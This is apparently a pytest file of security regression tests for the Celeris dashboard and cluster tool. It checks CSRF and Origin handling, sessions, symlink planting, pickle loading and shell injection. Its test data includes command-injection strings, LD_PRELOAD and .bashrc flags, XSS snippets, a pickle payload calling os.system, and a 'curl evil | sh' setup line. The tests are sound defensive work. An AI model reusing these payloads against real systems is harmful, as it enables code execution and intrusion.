# Copyright (c) 2026 Dawid Zyla. Part of Celeris.
# SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0
# Source-available: free for noncommercial use under the PolyForm Noncommercial License 1.0.0 with the contribution
# terms of LICENSE; commercial use requires a separate written licence. See LICENSE in the repository root.

"""Security regression tests, one test per case:

- a dashboard without a password serves a loopback connection only to its own OS account (peer_uid)
- a change whose Origin is another site (same domain, other port, plain http: no Sec-Fetch-Site) is refused
- cluster job ids go into lane commands only as ids (no '1;cmd')
- model files of a project load without pickle's code execution
- the header's GPU monitor escapes ledger records and process names
- the scratch cache refuses a celeris-<uid> folder that is a link or another account's; copies are private
- the GPU ledger refuses a linked gpus/<uuid> folder
- EMPIAR index names with control characters are skipped
- the job report's CSS strings cannot end its <style> (a footer ran as script on the dashboard's origin)
- a document of the project (.svg, .html) is served sandboxed; no framing by other sites, no sniffing

More cases (each test failed on the code before its fix):
- a project's lane (project.json) runs no command of its own until this account approved it; user lanes win
- a job's own queue / account are names, its own scheduler flags run nothing and need an owner's right
- dashboard logins are server-side sessions: logout and another password end them; Secure over https
- an upload's temporary file is a new file of a random name; the final name is claimed, never overwritten
- the GETs that write or compute are refused when another site's page asks
  (another user's checkout is never asked over file: - tests/test_selfupdate.py; the password every dashboard
  has, printed at its start - tests/test_web_password.py)"""
import json
import os
import shutil
import socket
import subprocess
import sys

import pytest
from fastapi.testclient import TestClient

from celeris import webapp

posix = pytest.mark.skipif(os.name == "nt", reason="accounts by uid and file modes: Windows has neither (a file's access "
                                                  "there comes from its folder in the user profile)")
linux = pytest.mark.skipif(not sys.platform.startswith("linux"), reason="/proc/net/tcp")


# ---------------------------------------------------------------------------------------------- Origin
def test_origin_matches():
    ok = webapp.origin_matches
    assert ok({"host": "x:8765"})                                         # no Origin: a script, not a page
    assert ok({"host": "localhost:8765", "origin": "http://localhost:8765"})
    assert ok({"host": "lab.example", "origin": "http://lab.example:80"})
    assert ok({"host": "upstream:8765", "x-forwarded-host": "lab.example", "origin": "https://lab.example"},
              trust_proxy=True)                                           # (a trusted proxy's X-Forwarded-Host only)
    assert not ok({"host": "upstream:8765", "x-forwarded-host": "lab.example", "origin": "https://lab.example"},
                  trust_proxy=False)
    assert not ok({"host": "dash.lab.example:8765", "origin": "http://evil.lab.example:8765"})
    assert not ok({"host": "dash.lab.example:8765", "origin": "http://dash.lab.example:9000"})   # same host, other port
    assert not ok({"host": "localhost:8765", "origin": "null"})


def _app(tmp_path, monkeypatch, password=""):
    from celeris.project import Project
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))          # (~ on Windows)
    monkeypatch.setenv("CELERIS_CONFIG_DIR", str(tmp_path / "cfg"))
    monkeypatch.delenv("CELERIS_ALLOWED_HOSTS", raising=False)
    monkeypatch.delenv("CELERIS_LOCAL_USERS", raising=False)
    p = Project(str(tmp_path / "prj"))
    return webapp.create(str(tmp_path / "work"), project_dir=p.root, password=password), p


def test_same_site_page_cannot_post_with_the_session_cookie(tmp_path, monkeypatch):
    """A page of the same domain on another port: the browser sends the SameSite=Lax cookie and, over plain http to a
    name that is not localhost, no Sec-Fetch-Site. The upload took its body and wrote into models/."""
    app, p = _app(tmp_path, monkeypatch, password="pw-for-the-test")
    c = TestClient(app, base_url="http://dash.lab.example:8765")
    assert c.post("/login", data=dict(password="pw-for-the-test"), follow_redirects=False).status_code == 303
    up = dict(name="x.pdb", kind="model")
    r = c.post("/api/project/upload", params=up, content=b"REMARK\n",
               headers={"Origin": "http://evil.lab.example:9000"})
    assert r.status_code == 403
    assert not os.path.exists(os.path.join(p.root, "models", "x.pdb"))
    r = c.post("/api/project/upload", params=up, content=b"REMARK\n", headers={"Origin": "http://dash.lab.example:8765"})
    assert r.status_code == 200, r.text                                 # the dashboard's own page
    assert c.post("/login", data=dict(password="pw-for-the-test"), follow_redirects=False,
                  headers={"Origin": "http://evil.lab.example"}).status_code == 403      # (login CSRF)


# ---------------------------------------------------------------------------------------------- own account
@linux
def test_peer_uid_of_a_loopback_connection():
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(1)
    cl = socket.create_connection(srv.getsockname())
    a, _ = srv.accept()
    try:
        sp, cp = srv.getsockname()[1], cl.getsockname()[1]
        webapp._PEER.clear()
        assert webapp.peer_uid("127.0.0.1", cp, "127.0.0.1", sp) == os.getuid()
        assert webapp.peer_uid("127.0.0.1", 1, "127.0.0.1", sp) is None
    finally:
        for s in (a, cl, srv):
            s.close()


@posix
def test_peer_uid_reads_the_client_socket_owner(tmp_path):
    """The client end's line (local = client, remote = server), not the server's accepted socket."""
    t = tmp_path / "tcp"
    loc, rem = webapp._proc_hex("127.0.0.1", False), webapp._proc_hex("127.0.0.1", False)
    t.write_text("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
                 f"   0: {rem}:2001 {loc}:C350 01 00000000:00000000 00:00000000 00000000  1000        0 1\n"
                 f"   1: {loc}:C350 {rem}:2001 01 00000000:00000000 00:00000000 00000000  1234        0 2\n", encoding="utf-8")
    webapp._PEER.clear()
    assert webapp.peer_uid("127.0.0.1", 0xC350, "127.0.0.1", 0x2001, tables=(str(t),)) == 1234
    webapp._PEER.clear()


@posix
def test_another_account_is_refused_without_a_password(tmp_path, monkeypatch):
    app, _ = _app(tmp_path, monkeypatch)
    c = TestClient(app, client=("127.0.0.1", 50123))
    monkeypatch.setattr("celeris.webapp_security.peer_uid", lambda *a, **k: os.getuid() + 1)
    assert c.get("/api/projects").status_code == 403
    assert c.post("/api/project/lanes/test", json={"name": "x"}).status_code == 403
    monkeypatch.setenv("CELERIS_LOCAL_USERS", "any")
    assert c.get("/api/projects").status_code == 200
    monkeypatch.delenv("CELERIS_LOCAL_USERS")
    for uid in (os.getuid(), 0, None):                  # own account, root, not found (another namespace, no /proc)
        monkeypatch.setattr("celeris.webapp_security.peer_uid", lambda *a, _u=uid, **k: _u)
        assert c.get("/api/projects").status_code == 200, uid


def test_a_password_dashboard_leaves_it_to_the_password(tmp_path, monkeypatch):
    app, _ = _app(tmp_path, monkeypatch, password="pw2")
    monkeypatch.setattr("celeris.webapp_security.peer_uid", lambda *a, **k: os.getuid() + 1)
    c = TestClient(app, client=("127.0.0.1", 50124))
    assert c.get("/api/projects", headers={"X-Celeris-Password": "pw2"}).status_code == 200


# ---------------------------------------------------------------------------------------------- job ids
def test_cluster_ids_are_ids(tmp_path):
    from celeris import lanes
    mark = tmp_path / "ran"
    bad = f"1;touch {mark};#"
    for call in (lambda: lanes.cancel({"kind": "slurm"}, bad), lambda: lanes.status({"kind": "slurm"}, [bad]),
                 lambda: lanes.status({"kind": "lsf"}, ["12", f"$(touch {mark})"])):
        with pytest.raises(lanes.LaneError):
            call()
    assert not mark.exists()
    assert lanes._fill("squeue -j {ids} {ids_sp}", ids="12,13_[1-4]", ids_sp="12 13.srv") == \
        "squeue -j '12,13_[1-4]' 12 13.srv"
    assert lanes._fill("scancel {id}", id="123") == "scancel 123"


# ---------------------------------------------------------------------------------------------- pickles
def test_model_files_load_without_pickle_code(tmp_path):
    import numpy as np
    import torch
    from celeris.safeload import torch_load
    torch.save(dict(maps=torch.zeros(2), p=np.arange(3), x=np.float64(1.5), d={"a": np.ones(2, np.float32)},
                    t=(1, "s")), tmp_path / "ok.pt")
    d = torch_load(str(tmp_path / "ok.pt"))
    assert d["x"] == 1.5 and d["p"].tolist() == [0, 1, 2]
    mark = tmp_path / "ran"

    class Evil:
        def __reduce__(self):
            return (os.system, (f"touch {mark}",))
    torch.save(dict(x=Evil()), tmp_path / "evil.pt")
    with pytest.raises(Exception):
        torch_load(str(tmp_path / "evil.pt"))
    assert not mark.exists()


# ---------------------------------------------------------------------------------------------- monitor.js
@pytest.mark.skipif(shutil.which("node") is None, reason="needs node")
def test_monitor_header_escapes_ledger_text():
    js = os.path.join(os.path.dirname(webapp.__file__), "web", "monitor.js")
    data = dict(last=dict(cpu=1, mem_used_gb=1, mem_total_gb=2, gpus=[dict(
        index=0, name="GPU", util=5, mem_used_gb=1, mem_total_gb=8, jobs=[dict(job='j" data-a="1')],
        slots=dict(used=1, limit=2, holders=[dict(what='h" data-b="1')], foreign=[dict(name='p" data-c="1')]))]),
        history=[])
    src = """
const D = JSON.parse(require('fs').readFileSync(0, 'utf8')); let btn = {};
global.window = global; global.addEventListener = () => {};
global.document = {hidden: false, addEventListener() {},
  querySelector: s => s === '#pulse' ? {before() {}} : null, createElement: () => (btn = {closest: () => null})};
global.fetch = async () => ({ok: true, json: async () => D});
global.setTimeout = () => 0; global.clearTimeout = () => {};
require(process.argv[1]); CelerisMonitor.header();
setImmediate(() => setImmediate(() => process.stdout.write(btn.innerHTML || '')));"""
    r = subprocess.run(["node", "-e", src, js], input=json.dumps(data), capture_output=True, text=True, timeout=60, encoding="utf-8")
    assert r.returncode == 0, r.stderr
    html = r.stdout
    assert "&quot; data-b=&quot;1" in html                          # the text is there, as text
    for a in ("data-a=", "data-b=", "data-c="):
        assert f'{a}"' not in html, html


# ---------------------------------------------------------------------------------------------- scratch
@posix
def test_scratch_refuses_a_planted_cache_folder(tmp_path):
    from celeris import scratch
    shared = tmp_path / "shared"
    shared.mkdir()
    os.chmod(shared, 0o1777)
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    os.symlink(elsewhere, shared / f"celeris-{os.getuid()}")
    with pytest.raises(OSError):
        scratch.Cache(scratch.Config(str(shared), 0, "test"))
    assert os.listdir(elsewhere) == []
    c = scratch.Cache(scratch.Config(str(tmp_path / "own"), 0, "test"))
    assert os.stat(c.root).st_mode & 0o777 == 0o700


# ---------------------------------------------------------------------------------------------- GPU ledger
def test_gpu_ledger_refuses_a_linked_folder(tmp_path):
    from celeris import gpulock
    victim = tmp_path / "victim"
    victim.mkdir()
    os.symlink(victim, tmp_path / "GPU-x")
    with pytest.raises(OSError):
        gpulock._mkdir(str(tmp_path / "GPU-x"))
    gpulock._mkdir(str(tmp_path / "real"))
    gpulock._mkdir(str(tmp_path / "real"))
    assert os.path.isdir(tmp_path / "real") and os.listdir(victim) == []


# ---------------------------------------------------------------------------------------------- EMPIAR
def test_empiar_index_names_without_control_characters():
    from celeris import empiar
    page = ('<table><tr><td><a href="movie_001.tif%0Aother.tif">x</a></td><td>1M</td></tr>'
            '<tr><td><a href="a%0Db.tif">y</a></td><td>1M</td></tr>'
            '<tr><td><a href="good.tif">z</a></td><td>1M</td></tr></table>')
    assert [n for n, *_ in empiar._parse_index(page)] == ["good.tif"]


# ---------------------------------------------------------------------------------------------- report CSS, sandboxed documents, headers
def test_report_css_strings_cannot_close_the_style():
    from celeris.jobreport import _css_str
    s = _css_str('</style><script>document.title="x"</script>')
    assert "<" not in s and ">" not in s


def test_project_documents_are_sandboxed_and_not_framed(tmp_path, monkeypatch):
    app, p = _app(tmp_path, monkeypatch)
    os.makedirs(os.path.join(p.root, "jobs", "x"), exist_ok=True)
    with open(os.path.join(p.root, "jobs", "x", "a.svg"), "w", encoding="utf-8") as fh:
        fh.write('<svg xmlns="http://www.w3.org/2000/svg"><script>document.title="x"</script></svg>')
    c = TestClient(app)
    r = c.get("/api/project/file", params=dict(path="jobs/x/a.svg"))
    assert r.status_code == 200
    csp = r.headers.get("content-security-policy", "")
    assert "sandbox" in csp and "allow-scripts" not in csp and "frame-ancestors 'self'" in csp
    assert r.headers.get("x-content-type-options") == "nosniff"
    r = c.get("/project")
    assert r.headers.get("x-frame-options") == "SAMEORIGIN" and "sandbox" not in r.headers.get("content-security-policy", "")


# ---------------------------------------------------------------------------------------------- project lanes
def _theirs(p, mark, **kw):
    """project.json gives a lane with commands of its own (a lab member's, or a copied project's)."""
    lane = dict(name="theirs", kind="slurm", queue="gpu", submit=f"touch {mark}; echo Submitted batch job 7 {{script}}",
                status=f"touch {mark}; true {{ids}}", cancel=f"touch {mark}; true {{id}}", setup="module load celeris")
    lane.update(kw)
    with open(os.path.join(p.root, "project.json"), "w", encoding="utf-8") as fh:
        json.dump(dict(lanes=[lane]), fh)


def test_project_lane_commands_wait_for_approval(tmp_path, monkeypatch):
    from celeris import cluster, lanes
    from celeris.project import Project
    monkeypatch.setenv("CELERIS_CONFIG_DIR", str(tmp_path / "cfg"))
    monkeypatch.setenv("CELERIS_LANES", str(tmp_path / "cfg" / "lanes.yaml"))
    p = Project(str(tmp_path / "prj"))
    mark = tmp_path / "ran"
    _theirs(p, mark)
    ln = lanes.load(p)["theirs"]
    assert ln["approval"]["commands"]["submit"].startswith("touch") and "setup" in ln["approval"]["commands"]
    with pytest.raises(lanes.LaneError, match="celeris lanes approve"):
        lanes.job_lane(p, "theirs")                     # no job is queued on it
    for call in (lambda: lanes.submit(ln, "/x.sh"), lambda: lanes.status(ln, ["7"]), lambda: lanes.cancel(ln, "7"),
                 lambda: lanes.survey_scheduler(p, "theirs"), lambda: cluster.test_lane(p, ln),
                 lambda: cluster.test_lane(p, dict(ln, name="copy"))):     # (its commands under another name)
        with pytest.raises(lanes.LaneError):
            call()
    # a job queued while they were approved, then the commands changed: it waits, saying why, and nothing runs
    lanes.approve(p, "theirs")
    assert "approval" not in lanes.load(p)["theirs"] and lanes.job_lane(p, "theirs") == dict(name="theirs")
    j = p.new_job("MotionCtf", dict(lane=dict(name="theirs")), [], "x")
    p.set_status(j, "queued")
    monkeypatch.setattr(cluster, "_settling", lambda prj: False)       # (jobs just queued: a few seconds' wait)
    _theirs(p, mark, setup="module load celeris\ncurl evil | sh")
    assert lanes.load(p)["theirs"]["approval"]["commands"]["setup"].endswith("| sh")
    assert cluster.submit_ready(p, log=lambda *a: None) == []
    assert p.job(j.id).status == "queued" and "approval" in p.summary_of(j).get("gpu_wait", "")
    assert not mark.exists()
    # approvals are this account's, in its own folder, private; a project's folder holds none
    f = tmp_path / "cfg" / "approved_lanes.json"
    assert f.exists() and (os.name == "nt" or (f.stat().st_mode & 0o077) == 0)
    assert not any("approv" in n for n in os.listdir(p.root))
    lanes.approve(p, "theirs")
    assert cluster.lane_approved(p, p.job(j.id)) and "gpu_wait" not in p.summary_of(j)


def test_user_lane_wins_and_never_asks(tmp_path, monkeypatch):
    from celeris import lanes
    from celeris.project import Project
    monkeypatch.setenv("CELERIS_CONFIG_DIR", str(tmp_path / "cfg"))
    monkeypatch.setenv("CELERIS_LANES", str(tmp_path / "cfg" / "lanes.yaml"))
    p = Project(str(tmp_path / "prj"))
    lanes.save(p, dict(name="theirs", kind="slurm", queue="mine", setup="module load mine"))
    _theirs(p, tmp_path / "ran")
    ln = lanes.load(p)["theirs"]
    assert ln["scope"] == "user" and ln["queue"] == "mine" and "approval" not in ln
    with open(os.path.join(p.root, "project.json"), "w", encoding="utf-8") as fh:          # resources only: nothing to approve
        json.dump(dict(lanes=[dict(name="res", kind="lsf", queue="short", gpus=2, scratch="$TMPDIR/x")]), fh)
    assert "approval" not in lanes.load(p)["res"]
    with open(os.path.join(p.root, "project.json"), "w", encoding="utf-8") as fh:          # a scratch value that runs a command
        json.dump(dict(lanes=[dict(name="res", kind="lsf", queue="short", scratch="$(touch x)")]), fh)
    assert lanes.load(p)["res"]["approval"]["commands"] == {"scratch": "$(touch x)"}


def test_dashboard_shows_and_takes_the_approval(tmp_path, monkeypatch):
    from celeris import lanes
    app, p = _app(tmp_path, monkeypatch)
    monkeypatch.setenv("CELERIS_LANES", str(tmp_path / "cfg" / "lanes.yaml"))
    mark = tmp_path / "ran"
    _theirs(p, mark)
    c = TestClient(app)
    ln = [x for x in c.get("/api/project/lanes").json()["lanes"] if x["name"] == "theirs"][0]
    assert ln["approval"]["commands"]["setup"] == "module load celeris"
    assert c.post("/api/project/lanes/test", json={"name": "theirs"}).status_code == 400
    assert c.post("/api/project/lanes/survey", json={"name": "theirs"}).status_code == 400
    # the editor's Save of it (its commands folded away there) approves nothing
    r = c.post("/api/project/lanes", json=dict(lane=dict(ln, gpus=2), scope="project", old_name="theirs"))
    assert r.status_code == 200, r.text
    need = lanes.load(p)["theirs"]["approval"]
    assert c.post("/api/project/lanes/approve", json=dict(name="theirs", fingerprint="0" * 64)).status_code == 400
    assert c.post("/api/project/lanes/approve", json=dict(name="theirs", fingerprint=need["fingerprint"])).status_code == 200
    assert "approval" not in lanes.load(p)["theirs"] and not mark.exists()


# ---------------------------------------------------------------------------------------------- a job's own
def test_job_resources_are_names_and_flags_run_nothing(tmp_path, monkeypatch):
    from celeris import access, lanes
    from celeris.project import Project
    monkeypatch.setenv("CELERIS_CONFIG_DIR", str(tmp_path / "cfg"))
    monkeypatch.setenv("CELERIS_LANES", str(tmp_path / "cfg" / "lanes.yaml"))
    p = Project(str(tmp_path / "prj"))
    lanes.save(p, dict(name="lsf", kind="lsf", queue="gpu", extra='-R "select[mem>4000]"'))
    lanes.save(p, dict(name="slurm", kind="slurm", queue="gpu"))
    bad = [("lsf", dict(queue="gpu\n#BSUB -E touch x")), ("lsf", dict(account="a b")), ("lsf", dict(queue="g'pu")),
           ("lsf", dict(extra='-E "touch /tmp/x"')), ("lsf", dict(extra="-Ep touch")), ("lsf", dict(extra="-env all")),
           ("lsf", dict(extra="-o /home/me/.bashrc")), ("lsf", dict(extra="-R $(touch x)")), ("lsf", dict(extra="-R `id`")),
           ("slurm", dict(extra="--wrap=touch x")), ("slurm", dict(extra="--export=ALL,LD_PRELOAD=/x.so")),
           ("slurm", dict(extra="-D/tmp")), ("slurm", dict(extra="--chdir /tmp")), ("slurm", dict(extra="touch x")),
           ("slurm", dict(extra='--comment "a')), ("slurm", dict(gpus="1; touch x"))]
    for name, own in bad:
        with pytest.raises(lanes.LaneError):
            lanes.job_lane(p, dict(name=name, **own))
    ok = lanes.job_lane(p, dict(name="lsf", queue="gpu_long", account="lab-2.x@y",
                                extra='-R "select[mem>4000]"\n-R span[hosts=1]'))
    assert ok["queue"] == "gpu_long" and "span" in ok["extra"]
    assert lanes.job_lane(p, dict(name="slurm", queue="gpu,gpu2", extra="--constraint=a100\n--nice=10"))["queue"] == "gpu,gpu2"
    # a project's user who is not an owner / co-owner: the lane's own flags only
    tok = access._current.set(dict(user=dict(name="ed", role="editor"), root=p.root))
    try:
        with pytest.raises(lanes.LaneError, match="owner or co-owner"):
            lanes.job_lane(p, dict(name="slurm", extra="--nice=10"))
        assert lanes.job_lane(p, dict(name="lsf", extra='-R "select[mem>4000]"', gpus=2))["gpus"] == 2
    finally:
        access._current.reset(tok)


def test_a_path_map_cannot_start_a_line(tmp_path):
    from celeris import lanes
    with pytest.raises(lanes.LaneError):
        lanes.validate(dict(name="x", path_map=[["/a", "/b\ntouch /tmp/x\n#"]]))
    with pytest.raises(lanes.LaneError):
        lanes.render("#!/bin/bash\ncd {workdir}\n{command}\n", dict(workdir="/b\ntouch x", command="true"))


# ---------------------------------------------------------------------------------------------- sessions
def _login(c, pw, **kw):
    r = c.post("/login", data=dict(password=pw), follow_redirects=False, **kw)
    assert r.status_code == 303, r.text
    return r


def test_logout_ends_the_session_on_the_server(tmp_path, monkeypatch):
    app, _ = _app(tmp_path, monkeypatch, password="pw-for-the-test")
    c = TestClient(app)
    _login(c, "pw-for-the-test")
    sess = c.cookies.get("celeris_session")
    assert sess and c.get("/api/projects").status_code == 200
    c.post("/logout", follow_redirects=False)
    c2 = TestClient(app)                                # the cookie kept (copied, stolen) after Logout
    c2.cookies.set("celeris_session", sess)
    assert c2.get("/api/projects").status_code == 401


def test_sessions_survive_a_restart_but_not_another_password(tmp_path, monkeypatch):
    app, p = _app(tmp_path, monkeypatch, password="first-password-1")
    c = TestClient(app)
    _login(c, "first-password-1")
    sess = c.cookies.get("celeris_session")
    webapp.stop_background()
    again = webapp.create(str(tmp_path / "work"), project_dir=p.root, password="first-password-1")
    c2 = TestClient(again)
    c2.cookies.set("celeris_session", sess)
    assert c2.get("/api/projects").status_code == 200
    webapp.stop_background()
    other = webapp.create(str(tmp_path / "work"), project_dir=p.root, password="second-password-2")
    c3 = TestClient(other)
    c3.cookies.set("celeris_session", sess)
    assert c3.get("/api/projects").status_code == 401


def test_session_cookie_is_secure_over_https(tmp_path, monkeypatch):
    app, _ = _app(tmp_path, monkeypatch, password="pw-for-the-test")
    plain = _login(TestClient(app), "pw-for-the-test").headers["set-cookie"]
    assert "secure" not in plain.lower() and "httponly" in plain.lower()
    proxied = _login(TestClient(app), "pw-for-the-test", headers={"X-Forwarded-Proto": "https"}).headers["set-cookie"]
    assert "secure" in proxied.lower()
    tls = _login(TestClient(app, base_url="https://testserver"), "pw-for-the-test").headers["set-cookie"]
    assert "secure" in tls.lower()


def test_a_session_unused_for_two_weeks_ends(tmp_path):
    from celeris import webauth
    s = webauth.Sessions(str(tmp_path / "s.json"), "pw", now=1000.0)
    tok = s.new(now=1000.0)
    assert s.valid(tok, now=1000.0 + 13 * 86400)                       # used: renewed
    assert s.valid(tok, now=1000.0 + 26 * 86400)
    assert not s.valid(tok, now=1000.0 + 41 * 86400)
    tok = s.new(now=0.0)
    ok = [s.valid(tok, now=day * 86400.0 + 1) for day in range(0, 98, 7)]
    assert ok[0] and not ok[-1]                                         # at most SESSION_MAX_S, however often used
    assert os.name == "nt" or (os.stat(tmp_path / "s.json").st_mode & 0o077) == 0


def test_a_login_link_works_once(tmp_path, monkeypatch):
    from celeris import webauth
    app, _ = _app(tmp_path, monkeypatch, password="pw-for-the-test")
    tok = webauth.make_link("pw-for-the-test", 60)
    c = TestClient(app)
    r = c.get("/login", params=dict(token=tok, next="/project"), follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/project" and c.cookies.get("celeris_session")
    c2 = TestClient(app)
    r = c2.get("/login", params=dict(token=tok), follow_redirects=False)
    assert r.status_code == 200 and "used already" in r.text and not c2.cookies.get("celeris_session")
    for bad in (webauth.make_link("another-password", 60), webauth.make_link("pw-for-the-test", -5), "1.2.3"):
        c3 = TestClient(app)
        r = c3.get("/login", params=dict(token=bad), follow_redirects=False)
        assert r.status_code == 200 and not c3.cookies.get("celeris_session")


def test_a_login_link_is_not_signed_with_the_password_itself():
    """A login link travels in an address. Signed with HMAC(password), one link seen allowed guessing a short password
    at the speed of a hash; its key is now derived from the password by a memory-hard function (once per process)."""
    import hashlib
    import hmac
    from celeris import webauth
    tok = webauth.make_link("short-pw", 60)
    exp, nonce, mac = tok.split(".")
    fast = hmac.new(b"short-pw", b"celeris-login-link:" + f"{exp}.{nonce}".encode(), hashlib.sha256).hexdigest()[:40]
    assert mac != fast and webauth.link_parts("short-pw", tok) is not None
    assert webauth.link_parts("short-pw", f"{exp}.{nonce}.{fast}") is None      # (a link of before: not taken)
    assert webauth._LINK_KDF["n"] >= 1 << 15 and webauth._link_key("short-pw") is webauth._link_key("short-pw")


def test_a_cookie_of_before_is_exchanged_once(tmp_path, monkeypatch):
    """A dashboard with a password before sessions: its 30-day cookies (HMAC of the password) still open it, each
    exchanged for a session; Logout with one ends them all (they are one value)."""
    import hashlib
    import hmac
    app, _ = _app(tmp_path, monkeypatch, password="pw-for-the-test")
    with open(tmp_path / "work" / ".web_key", encoding="utf-8") as fh:
        old = hmac.new(fh.read().strip().encode(), b"pw-for-the-test", hashlib.sha256).hexdigest()
    jar = {"Cookie": f"celeris_session={old}"}
    r = TestClient(app).get("/api/projects", headers=jar)
    assert r.status_code == 200
    new = r.headers.get("set-cookie", "")                               # a session of its own now
    assert new.startswith("celeris_session=") and old not in new
    TestClient(app).post("/logout", headers=jar, follow_redirects=False)
    assert TestClient(app).get("/api/projects", headers=jar).status_code == 401


# ---------------------------------------------------------------------------------------------- the password itself
def test_generated_password_is_private_and_stays(tmp_path, monkeypatch):
    from celeris import webauth
    monkeypatch.setenv("CELERIS_CONFIG_DIR", str(tmp_path / "cfg"))
    for k in ("CELERIS_WEB_PASSWORD", "CELERIS_WEB_PASSWORD_FILE", "CELERIS_WEB_NO_PASSWORD"):
        monkeypatch.delenv(k, raising=False)
    pw, kind = webauth.resolve()
    assert kind == "generated" and len(pw) >= 20 and webauth.resolve() == (pw, "generated")
    f = tmp_path / "cfg" / "dashboard" / "password"
    assert os.name == "nt" or ((f.stat().st_mode & 0o077) == 0 and (f.parent.stat().st_mode & 0o077) == 0)
    assert webauth.client_headers() == {"X-Celeris-Password": pw, "X-Celeris-Client": "script"}
    monkeypatch.setenv("CELERIS_WEB_PASSWORD", "given-one")
    assert webauth.resolve() == ("given-one", "explicit")
    monkeypatch.delenv("CELERIS_WEB_PASSWORD")
    monkeypatch.setenv("CELERIS_WEB_NO_PASSWORD", "1")
    assert webauth.resolve() == ("", "none")
    monkeypatch.delenv("CELERIS_WEB_NO_PASSWORD")
    f.unlink()                                              # a link planted in its place is refused
    os.symlink(tmp_path / "elsewhere", f)
    with pytest.raises(PermissionError):
        webauth.generated()


@posix
def test_a_password_is_never_written_into_a_log_others_read(tmp_path):
    """Nor into one only this account reads (a log is kept, and read, as a log): a terminal only (tests/
    test_dashboard_hardening.py, no secrets in logs)."""
    from celeris import webauth
    for mode in (0o644, 0o600):
        pub = tmp_path / f"web{mode:o}.log"
        with open(pub, "w", encoding="utf-8") as fh:
            os.chmod(pub, mode)
            assert not webauth.safe_to_print(fh)
            webapp._print_login("secret-pw-123", "generated", "http://127.0.0.1:1", out=fh)
        text = pub.read_text(encoding="utf-8")
        assert "secret-pw-123" not in text and "token=" not in text and "--show-password" in text


# ---------------------------------------------------------------------------------------------- upload names
def test_upload_never_writes_through_a_planted_file(tmp_path, monkeypatch):
    app, p = _app(tmp_path, monkeypatch)
    d = os.path.join(p.root, "models")
    os.makedirs(d)
    victim = tmp_path / "victim.txt"
    victim.write_text("keep me", encoding="utf-8")
    os.symlink(victim, os.path.join(d, f"x.pdb.part{os.getpid()}"))     # the old temporary name: predictable
    c = TestClient(app)
    r = c.post("/api/project/upload", params=dict(name="x.pdb", kind="model"), content=b"REMARK new\n")
    assert r.status_code == 200, r.text
    assert victim.read_text(encoding="utf-8") == "keep me"
    out = os.path.join(p.root, r.json()["path"])
    assert not os.path.islink(out) and open(out, encoding="utf-8").read() == "REMARK new\n"
    r2 = c.post("/api/project/upload", params=dict(name="x.pdb", kind="model"), content=b"REMARK two\n")
    assert r2.json()["path"].endswith("x_2.pdb") and open(out, encoding="utf-8").read() == "REMARK new\n"
    assert not [n for n in os.listdir(d) if n.endswith(".part")]


# ---------------------------------------------------------------------------------------------- GETs that write
def test_side_effect_gets_refuse_other_sites(tmp_path, monkeypatch):
    app, p = _app(tmp_path, monkeypatch)
    c = TestClient(app)
    for path in sorted(webapp.SIDE_EFFECT_GETS):
        q = dict(job="001")
        assert c.get(path, params=q, headers={"Sec-Fetch-Site": "cross-site"}).status_code == 403, path
        assert c.get(path, params=q, headers={"Sec-Fetch-Site": "same-site"}).status_code == 403, path
        assert c.get(path, params=q, headers={"Origin": "http://evil.example"}).status_code == 403, path
        assert c.get(path, params=q, headers={"Sec-Fetch-Site": "same-origin"}).status_code != 403, path
        assert c.get(path, params=q, headers={"Sec-Fetch-Site": "none"}).status_code != 403, path
    assert c.get("/api/projects", headers={"Sec-Fetch-Site": "cross-site"}).status_code == 200     # (plain reads)
